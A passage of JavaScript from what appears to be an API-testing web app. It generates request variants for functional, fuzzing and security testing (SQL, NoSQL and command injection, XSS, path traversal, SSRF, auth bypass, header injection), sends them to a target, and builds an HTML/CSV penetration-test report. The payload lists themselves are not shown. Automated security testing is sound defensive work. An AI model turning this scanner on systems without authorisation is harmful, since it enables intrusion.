        test_type: 'happy_path',
        test_category: 'Functional',
        payload_used: 'Original request',
        payload_desc: 'Baseline test with original values'
    });

    // 2. HTTP Method Testing
    const methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS', 'HEAD'];
    methods.forEach(method => {
        if (method !== baseReq.method) {
            const variant = clone(baseReq);
            variant.method = method;
            variant.name = `HTTP Method: ${method}`;
            variant.test_type = 'http_method';
            variant.test_category = 'HTTP Method';
            variant.payload_used = method;
            variant.payload_desc = `Testing endpoint with ${method} method instead of ${baseReq.method}`;
            variants.push(variant);
        }
    });

    // Helper function to add security tests to a field
    const addSecurityTests = (fieldType, fieldKey, setValue) => {
        // SQL Injection Tests
        secPayloads.sqli.forEach((sqli, idx) => {
            const variant = clone(baseReq);
            setValue(variant, sqli.payload);
            variant.name = `SQLi #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_sqli';
            variant.test_category = 'SQL Injection';
            variant.payload_used = sqli.payload;
            variant.payload_desc = sqli.desc;
            variants.push(variant);
        });

        // XSS Tests
        secPayloads.xss.forEach((xss, idx) => {
            const variant = clone(baseReq);
            setValue(variant, xss.payload);
            variant.name = `XSS #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_xss';
            variant.test_category = 'Cross-Site Scripting';
            variant.payload_used = xss.payload;
            variant.payload_desc = xss.desc;
            variants.push(variant);
        });

        // Path Traversal Tests
        secPayloads.pathTraversal.forEach((pt, idx) => {
            const variant = clone(baseReq);
            setValue(variant, pt.payload);
            variant.name = `PathTraversal #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_path_traversal';
            variant.test_category = 'Path Traversal';
            variant.payload_used = pt.payload;
            variant.payload_desc = pt.desc;
            variants.push(variant);
        });

        // SSRF Tests (for URL-like fields)
        if (fieldKey.toLowerCase().includes('url') || fieldKey.toLowerCase().includes('path') || fieldKey.toLowerCase().includes('file') || fieldKey.toLowerCase().includes('redirect')) {
            secPayloads.ssrf.forEach((ssrf, idx) => {
                const variant = clone(baseReq);
                setValue(variant, ssrf.payload);
                variant.name = `SSRF #${idx + 1} ${fieldType}: ${fieldKey}`;
                variant.test_type = 'security_ssrf';
                variant.test_category = 'Server-Side Request Forgery';
                variant.payload_used = ssrf.payload;
                variant.payload_desc = ssrf.desc;
                variants.push(variant);
            });
        }

        // Command Injection Tests
        secPayloads.cmdInjection.forEach((cmd, idx) => {
            const variant = clone(baseReq);
            setValue(variant, cmd.payload);
            variant.name = `CmdInject #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_cmd_injection';
            variant.test_category = 'Command Injection';
            variant.payload_used = cmd.payload;
            variant.payload_desc = cmd.desc;
            variants.push(variant);
        });

        // NoSQL Injection Tests
        secPayloads.nosql.forEach((nosql, idx) => {
            const variant = clone(baseReq);
            setValue(variant, nosql.payload);
            variant.name = `NoSQL #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_nosql';
            variant.test_category = 'NoSQL Injection';
            variant.payload_used = nosql.payload;
            variant.payload_desc = nosql.desc;
            variants.push(variant);
        });

        // Auth Bypass Tests
        secPayloads.authBypass.forEach((auth, idx) => {
            const variant = clone(baseReq);
            setValue(variant, auth.payload);
            variant.name = `AuthBypass #${idx + 1} ${fieldType}: ${fieldKey}`;
            variant.test_type = 'security_auth_bypass';
            variant.test_category = 'Authentication Bypass';
            variant.payload_used = auth.payload;
            variant.payload_desc = auth.desc;
            variants.push(variant);
        });
    };

    // 3. Params Testing
    baseReq.params_list.forEach(p => {
        if (!p.enabled) return;

        // Missing Param
        const missing = clone(baseReq);
        missing.params_list = missing.params_list.filter(item => item.key !== p.key);
        missing.name = `Missing Param: ${p.key}`;
        missing.test_type = 'missing_param';
        missing.test_category = 'Functional';
        missing.payload_used = '[REMOVED]';
        missing.payload_desc = 'Parameter completely removed';
        variants.push(missing);

        // Empty Param
        const empty = clone(baseReq);
        const target = empty.params_list.find(item => item.key === p.key);
        if (target) target.value = '';
        empty.name = `Empty Param: ${p.key}`;
        empty.test_type = 'empty_param';
        empty.test_category = 'Functional';
        empty.payload_used = '[EMPTY]';
        empty.payload_desc = 'Empty string value';
        variants.push(empty);

        // Fuzz Payloads
        Object.entries(fuzzPayloads).forEach(([pType, pVal]) => {
            const fuzz = clone(baseReq);
            const fTarget = fuzz.params_list.find(item => item.key === p.key);
            if (fTarget) {
                if (pType === 'numeric' && !isNaN(fTarget.value)) return;
                if (pType === 'text' && isNaN(fTarget.value)) return;

                fTarget.value = pVal;
                fuzz.name = `Fuzz (${pType}) Param: ${p.key}`;
                fuzz.test_type = `fuzz_${pType}`;
                fuzz.test_category = 'Fuzzing';
                fuzz.payload_used = pVal.substring(0, 50) + (pVal.length > 50 ? '...' : '');
                fuzz.payload_desc = `${pType} fuzzing payload`;
                variants.push(fuzz);
            }
        });

        // Security Tests
        addSecurityTests('Param', p.key, (variant, payload) => {
            const target = variant.params_list.find(item => item.key === p.key);
            if (target) target.value = payload;
        });
    });

    // 4. Header Testing
    baseReq.headers_list.forEach(h => {
        if (!h.enabled) return;

        // Missing Header
        const missing = clone(baseReq);
        missing.headers_list = missing.headers_list.filter(item => item.key !== h.key);
        missing.name = `Missing Header: ${h.key}`;
        missing.test_type = 'missing_header';
        missing.test_category = 'Functional';
        missing.payload_used = '[REMOVED]';
        missing.payload_desc = 'Header completely removed';
        variants.push(missing);

        // Empty Header
        const empty = clone(baseReq);
        const target = empty.headers_list.find(item => item.key === h.key);
        if (target) target.value = '';
        empty.name = `Empty Header: ${h.key}`;
        empty.test_type = 'empty_header';
        empty.test_category = 'Functional';
        empty.payload_used = '[EMPTY]';
        empty.payload_desc = 'Empty string value';
        variants.push(empty);

        // Header Injection
        secPayloads.headerInjection.forEach((hi, idx) => {
            const variant = clone(baseReq);
            const hTarget = variant.headers_list.find(item => item.key === h.key);
            if (hTarget) hTarget.value = hi.payload;
            variant.name = `HeaderInject #${idx + 1}: ${h.key}`;
            variant.test_type = 'security_header_injection';
            variant.test_category = 'Header Injection';
            variant.payload_used = hi.payload;
            variant.payload_desc = hi.desc;
            variants.push(variant);
        });
    });

    // 5. Body Fuzzing (JSON)
    if (baseReq.body_type === 'json') {
        try {
            const bodyObj = JSON.parse(baseReq.body);

            Object.keys(bodyObj).forEach(key => {
                // Missing Key
                const missing = clone(baseReq);
                const mBody = JSON.parse(missing.body);
                delete mBody[key];
                missing.body = JSON.stringify(mBody, null, 2);
                missing.name = `Body Missing: ${key}`;
                missing.test_type = 'body_missing';
                missing.test_category = 'Functional';
                missing.payload_used = '[REMOVED]';
                missing.payload_desc = 'JSON key removed';
                variants.push(missing);

                // Empty Value
                const empty = clone(baseReq);
                const eBody = JSON.parse(empty.body);
                eBody[key] = "";
                empty.body = JSON.stringify(eBody, null, 2);
                empty.name = `Body Empty: ${key}`;
                empty.test_type = 'body_empty';
                empty.test_category = 'Functional';
                empty.payload_used = '[EMPTY]';
                empty.payload_desc = 'Empty string value';
                variants.push(empty);

                // Fuzz Payloads
                Object.entries(fuzzPayloads).forEach(([pType, pVal]) => {
                    const fuzz = clone(baseReq);
                    const fBody = JSON.parse(fuzz.body);
                    fBody[key] = pVal;
                    fuzz.body = JSON.stringify(fBody, null, 2);
                    fuzz.name = `Body Fuzz (${pType}): ${key}`;
                    fuzz.test_type = `body_fuzz_${pType}`;
                    fuzz.test_category = 'Fuzzing';
                    fuzz.payload_used = pVal.substring(0, 50) + (pVal.length > 50 ? '...' : '');
                    fuzz.payload_desc = `${pType} fuzzing payload`;
                    variants.push(fuzz);
                });

                // Security Tests for JSON body
                addSecurityTests('Body', key, (variant, payload) => {
                    const bBody = JSON.parse(variant.body);
                    bBody[key] = payload;
                    variant.body = JSON.stringify(bBody, null, 2);
                });
            });
        } catch (e) { }
    }

    // 6. Body Fuzzing (Form Data)
    if (baseReq.body_type === 'form-data') {
        baseReq.body_form_data_list.forEach(p => {
            if (!p.enabled || !p.key) return;

            // Missing
            const missing = clone(baseReq);
            missing.body_form_data_list = missing.body_form_data_list.filter(item => item.key !== p.key);
            missing.name = `Form Missing: ${p.key}`;
            missing.test_type = 'form_missing';
            missing.test_category = 'Functional';
            missing.payload_used = '[REMOVED]';
            missing.payload_desc = 'Form field removed';
            variants.push(missing);

            // Empty
            const empty = clone(baseReq);
            const item = empty.body_form_data_list.find(i => i.key === p.key);
            if (item) item.value = '';
            empty.name = `Form Empty: ${p.key}`;
            empty.test_type = 'form_empty';
            empty.test_category = 'Functional';
            empty.payload_used = '[EMPTY]';
            empty.payload_desc = 'Empty string value';
            variants.push(empty);

            // Fuzz Payloads
            Object.entries(fuzzPayloads).forEach(([pType, pVal]) => {
                const fuzz = clone(baseReq);
                const tfItem = fuzz.body_form_data_list.find(i => i.key === p.key);
                if (tfItem) {
                    tfItem.value = pVal;
                    fuzz.name = `Form Fuzz (${pType}): ${p.key}`;
                    fuzz.test_type = `form_fuzz_${pType}`;
                    fuzz.test_category = 'Fuzzing';
                    fuzz.payload_used = pVal.substring(0, 50) + (pVal.length > 50 ? '...' : '');
                    fuzz.payload_desc = `${pType} fuzzing payload`;
                    variants.push(fuzz);
                }
            });

            // Security Tests for Form Data
            addSecurityTests('Form', p.key, (variant, payload) => {
                const fItem = variant.body_form_data_list.find(i => i.key === p.key);
                if (fItem) fItem.value = payload;
            });
        });
    }

    return variants;
},


                async runAiTest(variants) {
    toastr.info('Starting Penetration Test...');
    const results = [];
    let testedCount = 0;
    const totalCount = variants.length;

    for (const variant of variants) {
        testedCount++;

        // Update progress
        if (testedCount % 10 === 0 || testedCount === totalCount) {
            toastr.info(`Testing ${testedCount}/${totalCount}...`);
        }

        try {
            const res = await this.performRequest(variant);

            // Get severity for this test type
            const severity = this.getSeverityForTestType(variant.test_type);

            // Analyze security headers
            const headerIssues = this.analyzeSecurityHeaders(res.response_headers);

            // Detect vulnerabilities in response
            const vulnDetected = this.detectVulnerabilities(res.response_body, variant.test_type);

            // Custom Validation Logic
            let passed = false;
            let failureReason = '';

            if (res.status_code === 200) {
                passed = true;
                try {
                    if (res.response_body) {
                        const json = JSON.parse(res.response_body);
                        if (json && typeof json.code !== 'undefined') {
                            if (parseInt(json.code) !== 200) {
                                passed = false;
                                failureReason = `Data Code: ${json.code}`;
                            }
                        }
                        if (json && json.error) {
                            passed = false;
                            failureReason = typeof json.error === 'string' ? json.error : 'API Error';
                        }
                    }
                } catch (e) { }
            } else {
                failureReason = `HTTP ${res.status_code}`;
            }

            // Capture ACTUAL request details that were sent (after variable resolution)
            const actualReq = res.actual_request || {};
            const actualUrl = actualReq.url || this.resolveString(variant.url);
            const actualMethod = actualReq.method || variant.method;
            const actualHeaders = actualReq.headers || {};
            const actualBody = actualReq.body;

            // Format body for display
            let bodyForDisplay = '';
            if (actualBody) {
                if (typeof actualBody === 'object') {
                    bodyForDisplay = JSON.stringify(actualBody, null, 2);
                } else if (typeof actualBody === 'string') {
                    bodyForDisplay = actualBody;
                }
            }

            results.push({
                variant: variant.name,
                type: variant.test_type,
                category: variant.test_category || 'General',
                severity: severity,
                status: res.status_code,
                is_passed: passed ? 'PASS' : 'FAIL',
                failure_reason: failureReason,
                duration: res.duration_ms,
                size: res.size_bytes,
                method: actualMethod,
                url: actualUrl,
                req_params: '', // Params are now embedded in URL
                req_headers: JSON.stringify(actualHeaders),
                req_body: bodyForDisplay,
                payload_used: variant.payload_used || '',
                payload_desc: variant.payload_desc || '',
                response_headers: JSON.stringify(res.response_headers || {}),
                response_body: res.response_body || '',
                header_issues: headerIssues,
                vulnerabilities_detected: vulnDetected,
                error: null
            });
        } catch (e) {
            results.push({
                variant: variant.name,
                type: variant.test_type,
                category: variant.test_category || 'General',
                severity: this.getSeverityForTestType(variant.test_type),
                status: 0,
                is_passed: 'FAIL',
                failure_reason: 'Client Error',
                duration: 0,
                size: 0,
                method: variant.method,
                url: this.resolveString(variant.url),
                req_params: '',
                req_headers: '',
                req_body: '',
                payload_used: variant.payload_used || '',
                payload_desc: variant.payload_desc || '',
                response_headers: '',
                response_body: '',
                header_issues: [],
                vulnerabilities_detected: [],
                error: e.message
            });
        }

        await new Promise(r => setTimeout(r, 50));
    }

    this.downloadAiTestReport(results);
    toastr.success('Penetration Test Completed. Report downloaded.');
},

downloadAiTestReport(results) {
    const now = new Date();
    const timestamp = now.toISOString().replace(/[:.]/g, '-');

    // Calculate summary statistics
    const stats = {
        total: results.length,
        passed: results.filter(r => r.is_passed === 'PASS').length,
        failed: results.filter(r => r.is_passed === 'FAIL').length,
        critical: results.filter(r => r.severity === 'CRITICAL').length,
        high: results.filter(r => r.severity === 'HIGH').length,
        medium: results.filter(r => r.severity === 'MEDIUM').length,
        low: results.filter(r => r.severity === 'LOW').length,
        vulnsFound: results.filter(r => r.vulnerabilities_detected && r.vulnerabilities_detected.length > 0).length
    };

    // Group by category
    const byCategory = {};
    results.forEach(r => {
        if (!byCategory[r.category]) byCategory[r.category] = [];
        byCategory[r.category].push(r);
    });

    // Generate HTML Report
    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Penetration Test Report - ${timestamp}</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { 
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen, Ubuntu, sans-serif;
            background: linear-gradient(135deg, #1a1a2e 0%, #16213e 100%);
            color: #e0e0e0;
            min-height: 100vh;
            padding: 20px;
        }
        .container { max-width: 1400px; margin: 0 auto; }
        h1 { 
            text-align: center; 
            margin-bottom: 30px; 
            background: linear-gradient(90deg, #ff6b6b, #feca57, #48dbfb);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            font-size: 2.5em;
        }
        .summary-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
            gap: 15px;
            margin-bottom: 30px;
        }
        .stat-card {
            background: rgba(255,255,255,0.05);
            border-radius: 12px;
            padding: 20px;
            text-align: center;
            border: 1px solid rgba(255,255,255,0.1);
            transition: transform 0.2s, box-shadow 0.2s;
        }
        .stat-card:hover {
            transform: translateY(-2px);
            box-shadow: 0 8px 25px rgba(0,0,0,0.3);
        }
        .stat-card .number {
            font-size: 2.5em;
            font-weight: bold;
            margin-bottom: 5px;
        }
        .stat-card .label { font-size: 0.9em; opacity: 0.7; }
        .stat-card.critical .number { color: #ff4757; }
        .stat-card.high .number { color: #ffa502; }
        .stat-card.medium .number { color: #feca57; }
        .stat-card.low .number { color: #2ed573; }
        .stat-card.passed .number { color: #2ed573; }
        .stat-card.failed .number { color: #ff6b6b; }
        .stat-card.vuln .number { color: #ff4757; }
        
        .category-section {
            background: rgba(255,255,255,0.03);
            border-radius: 12px;
            margin-bottom: 20px;
            border: 1px solid rgba(255,255,255,0.1);
            overflow: hidden;
        }
        .category-header {
            background: rgba(255,255,255,0.05);
            padding: 15px 20px;
            font-size: 1.2em;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .category-header:hover { background: rgba(255,255,255,0.08); }
        .category-content { padding: 0; }
        
        .test-row {
            padding: 15px 20px;
            border-bottom: 1px solid rgba(255,255,255,0.05);
            display: grid;
            grid-template-columns: 2fr 1fr 80px 80px 120px;
            gap: 15px;
            align-items: center;
            cursor: pointer;
            transition: background 0.2s;
        }
        .test-row:hover { background: rgba(255,255,255,0.05); }
        .test-row:last-child { border-bottom: none; }
        
        .severity-badge {
            padding: 4px 10px;
            border-radius: 20px;
            font-size: 0.75em;
            font-weight: 600;
            text-transform: uppercase;
            display: inline-block;
        }
        .severity-CRITICAL { background: rgba(255,71,87,0.2); color: #ff4757; }
        .severity-HIGH { background: rgba(255,165,2,0.2); color: #ffa502; }
        .severity-MEDIUM { background: rgba(254,202,87,0.2); color: #feca57; }
        .severity-LOW { background: rgba(46,213,115,0.2); color: #2ed573; }
        .severity-INFO { background: rgba(72,219,251,0.2); color: #48dbfb; }
        
        .status-badge {
            padding: 4px 10px;
            border-radius: 20px;
            font-size: 0.75em;
            font-weight: 600;
        }
        .status-PASS { background: rgba(46,213,115,0.2); color: #2ed573; }
        .status-FAIL { background: rgba(255,107,107,0.2); color: #ff6b6b; }
        
        .http-status {
            font-weight: 600;
            padding: 4px 8px;
            border-radius: 4px;
        }
        .http-2xx { background: rgba(46,213,115,0.2); color: #2ed573; }
        .http-3xx { background: rgba(72,219,251,0.2); color: #48dbfb; }
        .http-4xx { background: rgba(254,202,87,0.2); color: #feca57; }
        .http-5xx { background: rgba(255,71,87,0.2); color: #ff4757; }
        .http-0xx { background: rgba(108,92,231,0.2); color: #a29bfe; }
        
        .details-panel {
            display: none;
            background: rgba(0,0,0,0.3);
            padding: 20px;
            margin: 0 10px 10px;
            border-radius: 8px;
        }
        .details-panel.open { display: block; }
        
        .detail-section {
            margin-bottom: 15px;
        }
        .detail-section h4 {
            color: #48dbfb;
            margin-bottom: 8px;
            font-size: 0.9em;
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        .detail-content {
            background: rgba(0,0,0,0.3);
            padding: 12px;
            border-radius: 6px;
            font-family: 'Monaco', 'Menlo', monospace;
            font-size: 0.85em;
            overflow-x: auto;
            white-space: pre-wrap;
            word-break: break-all;
            max-height: 300px;
            overflow-y: auto;
        }
        
        .vuln-alert {
            background: rgba(255,71,87,0.15);
            border-left: 4px solid #ff4757;
            padding: 12px;
            margin-bottom: 10px;
            border-radius: 0 6px 6px 0;
        }
        .vuln-alert strong { color: #ff6b6b; }
        
        .header-alert {
            background: rgba(254,202,87,0.15);
            border-left: 4px solid #feca57;
            padding: 12px;
            margin-bottom: 10px;
            border-radius: 0 6px 6px 0;
        }
        
        .info-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 10px;
            margin-bottom: 15px;
        }
        .info-item {
            background: rgba(255,255,255,0.05);
            padding: 10px;
            border-radius: 6px;
        }
        .info-label { font-size: 0.75em; opacity: 0.6; margin-bottom: 4px; }
        .info-value { font-weight: 500; }
        
        .toggle-icon { transition: transform 0.3s; }
        .category-section.collapsed .toggle-icon { transform: rotate(-90deg); }
        
        .download-section {
            text-align: center;
            margin-top: 30px;
            padding: 20px;
        }
        .btn {
            background: linear-gradient(90deg, #48dbfb, #0abde3);
            color: #1a1a2e;
            border: none;
            padding: 12px 30px;
            font-size: 1em;
            font-weight: 600;
            border-radius: 8px;
            cursor: pointer;
            margin: 5px;
            transition: transform 0.2s, box-shadow 0.2s;
        }
        .btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 5px 20px rgba(72,219,251,0.4);
        }
        
        .meta-info {
            text-align: center;
            font-size: 0.85em;
            opacity: 0.6;
            margin-bottom: 30px;
        }
        
        @media (max-width: 768px) {
            .test-row {
                grid-template-columns: 1fr;
                gap: 8px;
            }
            .summary-grid {
                grid-template-columns: repeat(2, 1fr);
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔒 Penetration Test Report</h1>
        <p class="meta-info">Generated: ${now.toLocaleString()} | Target: ${results[0]?.url || 'N/A'}</p>
        
        <div class="summary-grid">
            <div class="stat-card">
                <div class="number">${stats.total}</div>
                <div class="label">Total Tests</div>
            </div>
            <div class="stat-card passed">
                <div class="number">${stats.passed}</div>
                <div class="label">Passed</div>
            </div>
            <div class="stat-card failed">
                <div class="number">${stats.failed}</div>
                <div class="label">Failed</div>
            </div>
            <div class="stat-card critical">
                <div class="number">${stats.critical}</div>
                <div class="label">Critical</div>
            </div>
            <div class="stat-card high">
                <div class="number">${stats.high}</div>
                <div class="label">High</div>
            </div>
            <div class="stat-card medium">
                <div class="number">${stats.medium}</div>
                <div class="label">Medium</div>
            </div>
            <div class="stat-card low">
                <div class="number">${stats.low}</div>
                <div class="label">Low</div>
            </div>
            <div class="stat-card vuln">
                <div class="number">${stats.vulnsFound}</div>
                <div class="label">Vulns Found</div>
            </div>
        </div>
        
        ${Object.entries(byCategory).map(([category, tests]) => `
        <div class="category-section">
            <div class="category-header" onclick="toggleCategory(this)">
                <span>${category} (${tests.length} tests)</span>
                <span class="toggle-icon">▼</span>
            </div>
            <div class="category-content">
                ${tests.map((r, idx) => `
                <div class="test-row" onclick="toggleDetails('${category}-${idx}')">
                    <div>
                        <strong>${this.escapeHtml(r.variant)}</strong>
                        <div style="font-size:0.85em;opacity:0.7;margin-top:4px;">${this.escapeHtml(r.payload_desc || '')}</div>
                    </div>
                    <div><span class="severity-badge severity-${r.severity}">${r.severity}</span></div>
                    <div><span class="status-badge status-${r.is_passed}">${r.is_passed}</span></div>
                    <div><span class="http-status http-${Math.floor(r.status / 100)}xx">${r.status}</span></div>
                    <div style="font-size:0.85em;opacity:0.7;">${r.duration}ms / ${r.size}B</div>
                </div>
                <div class="details-panel" id="${category}-${idx}">
                    <div class="info-grid">
                        <div class="info-item">
                            <div class="info-label">METHOD</div>
                            <div class="info-value">${r.method}</div>
                        </div>
                        <div class="info-item">
                            <div class="info-label">URL</div>
                            <div class="info-value" style="word-break:break-all;">${this.escapeHtml(r.url)}</div>
                        </div>
                        <div class="info-item">
                            <div class="info-label">PAYLOAD USED</div>
                            <div class="info-value" style="word-break:break-all;">${this.escapeHtml(r.payload_used)}</div>
                        </div>
                        <div class="info-item">
                            <div class="info-label">TEST TYPE</div>
                            <div class="info-value">${r.type}</div>
                        </div>
                    </div>
                    
                    ${r.vulnerabilities_detected && r.vulnerabilities_detected.length > 0 ? `
                    <div class="detail-section">
                        <h4>⚠️ Vulnerabilities Detected</h4>
                        ${r.vulnerabilities_detected.map(v => `
                        <div class="vuln-alert">
                            <strong>${v.category.toUpperCase()}</strong>: ${v.description} 
                            <span class="severity-badge severity-${v.severity}" style="margin-left:10px;">${v.severity}</span>
                        </div>
                        `).join('')}
                    </div>
                    ` : ''}
                    
                    ${r.header_issues && r.header_issues.length > 0 ? `
                    <div class="detail-section">
                        <h4>🔐 Security Header Issues</h4>
                        ${r.header_issues.map(h => `
                        <div class="header-alert">
                            <strong>${h.header}</strong>: ${h.issue}
                            <span class="severity-badge severity-${h.severity}" style="margin-left:10px;">${h.severity}</span>
                        </div>
                        `).join('')}
                    </div>
                    ` : ''}
                    
                    <div class="detail-section">
                        <h4>Request Parameters</h4>
                        <div class="detail-content">${this.escapeHtml(r.req_params ? this.formatJson(r.req_params) : 'None')}</div>
                    </div>
                    
                    <div class="detail-section">
                        <h4>Request Headers</h4>
                        <div class="detail-content">${this.escapeHtml(r.req_headers ? this.formatJson(r.req_headers) : 'None')}</div>
                    </div>
                    
                    <div class="detail-section">
                        <h4>Request Body</h4>
                        <div class="detail-content">${this.escapeHtml(r.req_body || 'None')}</div>
                    </div>
                    
                    <div class="detail-section">
                        <h4>Response Headers</h4>
                        <div class="detail-content">${this.escapeHtml(r.response_headers ? this.formatJson(r.response_headers) : 'None')}</div>
                    </div>
                    
                    <div class="detail-section">
                        <h4>Response Body (Preview)</h4>
                        <div class="detail-content">${this.escapeHtml((r.response_body || '').substring(0, 2000))}${(r.response_body || '').length > 2000 ? '\\n\\n... (truncated)' : ''}</div>
                    </div>
                    
                    ${r.error ? `
                    <div class="detail-section">
                        <h4>❌ Error</h4>
                        <div class="vuln-alert">${this.escapeHtml(r.error)}</div>
                    </div>
                    ` : ''}
                </div>
                `).join('')}
            </div>
        </div>
        `).join('')}
        
        <div class="download-section">
            <button class="btn" onclick="downloadCSV()">📊 Download CSV</button>
            <button class="btn" onclick="window.print()">🖨️ Print Report</button>
        </div>
    </div>
    
    <script>
        const testResults = ${JSON.stringify(results)};
        
        function toggleCategory(el) {
            el.parentElement.classList.toggle('collapsed');
            const content = el.nextElementSibling;
            content.style.display = content.style.display === 'none' ? 'block' : 'none';
        }
        
        function toggleDetails(id) {
            event.stopPropagation();
            const panel = document.getElementById(id);
            panel.classList.toggle('open');
        }
        
        function downloadCSV() {
            const headers = ['Variant', 'Category', 'Test Type', 'Severity', 'Status Code', 'Result', 'Failure Reason', 
                'Duration (ms)', 'Size (bytes)', 'Method', 'URL', 'Payload Used', 'Payload Description',
                'Request Params', 'Request Headers', 'Request Body', 'Response Headers', 'Response Body', 
                'Vulnerabilities', 'Header Issues', 'Error'];
            
            const csvRows = [headers.join(',')];
            
            testResults.forEach(row => {
                const vulns = (row.vulnerabilities_detected || []).map(v => v.category + ': ' + v.description).join('; ');
                const headerIssues = (row.header_issues || []).map(h => h.header + ': ' + h.issue).join('; ');
                
                const values = [
                    '"' + (row.variant || '').replace(/"/g, '""') + '"',
                    '"' + (row.category || '').replace(/"/g, '""') + '"',
                    row.type,
                    row.severity,
                    row.status,
                    row.is_passed,
                    '"' + (row.failure_reason || '').replace(/"/g, '""') + '"',
                    row.duration,
                    row.size,
                    row.method,
                    '"' + (row.url || '').replace(/"/g, '""') + '"',
                    '"' + (row.payload_used || '').replace(/"/g, '""') + '"',
                    '"' + (row.payload_desc || '').replace(/"/g, '""') + '"',
                    '"' + (row.req_params || '').replace(/"/g, '""') + '"',
                    '"' + (row.req_headers || '').replace(/"/g, '""') + '"',
                    '"' + (row.req_body || '').replace(/"/g, '""') + '"',
                    '"' + (row.response_headers || '').replace(/"/g, '""') + '"',
                    '"' + ((row.response_body || '').substring(0, 500)).replace(/"/g, '""') + '"',
                    '"' + vulns.replace(/"/g, '""') + '"',
                    '"' + headerIssues.replace(/"/g, '""') + '"',
                    '"' + (row.error || '').replace(/"/g, '""') + '"'
                ];
                csvRows.push(values.join(','));
            });
            
            const blob = new Blob([csvRows.join('\\r\\n')], { type: 'text/csv;charset=utf-8;' });
            const url = URL.createObjectURL(blob);
            const link = document.createElement('a');
            link.href = url;
            link.download = 'pentest_report_${timestamp}.csv';
            link.click();
            URL.revokeObjectURL(url);
        }
    </script>
</body>
</html>`;

    // Download HTML Report
    const blob = new Blob([html], { type: 'text/html;charset=utf-8;' });
    const url = URL.createObjectURL(blob);

    const link = document.createElement("a");
    link.setAttribute("href", url);
    link.setAttribute("download", `pentest_report_${timestamp}.html`);
    document.body.appendChild(link);
    link.click();

    // Cleanup
    setTimeout(() => {
        document.body.removeChild(link);
        URL.revokeObjectURL(url);
    }, 100);
},

// Helper functions
escapeHtml(text) {
    if (!text) return '';
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
},

formatJson(str) {
    try {
        const obj = typeof str === 'string' ? JSON.parse(str) : str;
        return JSON.stringify(obj, null, 2);
    } catch (e) {
        return str;
    }
},

saveCurrentResponse() {
    if (!this.response) return;

    const name = prompt('Enter a name for this example:', 'Example Response');
    if (!name) return;

    const payload = {
        name: name,
        status_code: this.response.status_code,
        duration_ms: this.response.duration_ms,
        size_bytes: typeof this.response.size_bytes === 'number' ? this.response.size_bytes : 0,
        response_body: this.response.response_body,
        response_headers: this.response.response_headers
    };

    axios.post(`/api/collections/${this.currentRequest.collection_id}/requests/${this.currentRequest.id}/responses`, payload)
        .then(res => {
            if (!this.currentRequest.saved_responses) {
                this.currentRequest.saved_responses = [];
            }
            this.currentRequest.saved_responses.push(res.data);
            toastr.success('Response saved as example');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error saving response');
        });
},

deleteSavedResponse(responseId) {
    if (!confirm('Delete this example?')) return;

    axios.delete(`/api/collections/${this.currentRequest.collection_id}/requests/${this.currentRequest.id}/responses/${responseId}`)
        .then(() => {
            this.currentRequest.saved_responses = this.currentRequest.saved_responses.filter(r => r.id !== responseId);
            toastr.success('Example deleted');
        })
        .catch(err => {
            toastr.error('Error deleting example');
        });
},

viewSavedResponse(savedRes) {
    this.response = {
        status_code: savedRes.status_code,
        duration_ms: savedRes.duration_ms,
        size_bytes: savedRes.size_bytes,
        response_body: savedRes.response_body,
        response_headers: savedRes.response_headers
    };
    this.activeResponseTab = 'body';
    this.$nextTick(() => {
        Prism.highlightAll();
    });
},

clearResponse() {
    this.response = null;
},

copyResponse() {
    if (!this.response || !this.response.response_body) return;

    let content = this.response.response_body;
    if (typeof content === 'object') {
        content = JSON.stringify(content, null, 2);
    }

    navigator.clipboard.writeText(content).then(() => {
        toastr.success('Response copied to clipboard');
    });
},

// Helpers for Key-Value List
objToKeyValueList(obj) {
    if (!obj) return [];
    if (Array.isArray(obj)) return obj.map(item => ({
        key: item.key,
        value: item.value,
        enabled: item.enabled !== undefined ? item.enabled : true,
        type: item.type || 'text'
    }));
    return Object.entries(obj).map(([k, v]) => ({
        key: k,
        value: (v && typeof v === 'object') ? v.value : v,
        enabled: true,
        type: (v && typeof v === 'object' && v.type) ? v.type : 'text'
    }));
},

keyValueListToObj(list, includeDisabled = false) {
    if (includeDisabled) {
        // Return array of objects to preserve order and disabled state
        return list.filter(item => item.key && item.key.trim() !== '').map(item => ({
            key: item.key,
            value: item.value,
            enabled: item.enabled,
            type: item.type
        }));
    }

    const obj = {};
    list.forEach(item => {
        if (item.enabled && item.key) {
            if (item.type === 'file') {
                obj[item.key] = { type: 'file', value: item.value };
            } else {
                obj[item.key] = item.value;
            }
        }
    });
    return obj;
},

addKeyValueRow(list) {
    list.push({ key: '', value: '', enabled: true, type: 'text' });
},

handleAutoRow(list, index, el) {
    if (index === list.length - 1 && el.value) {
        this.addKeyValueRow(list);
    }
},

removeKeyValueRow(list, index) {
    list.splice(index, 1);
    if (list.length === 0) {
        list.push({ key: '', value: '', enabled: true });
    }
},

updateUrlFromParams() {
    if (!this.currentRequest) return;

    let url = this.currentRequest.url || '';
    // Remove existing query string
    const questionMarkIndex = url.indexOf('?');
    let baseUrl = questionMarkIndex !== -1 ? url.substring(0, questionMarkIndex) : url;

    const params = this.currentRequest.params_list
        .filter(p => p.enabled && p.key)
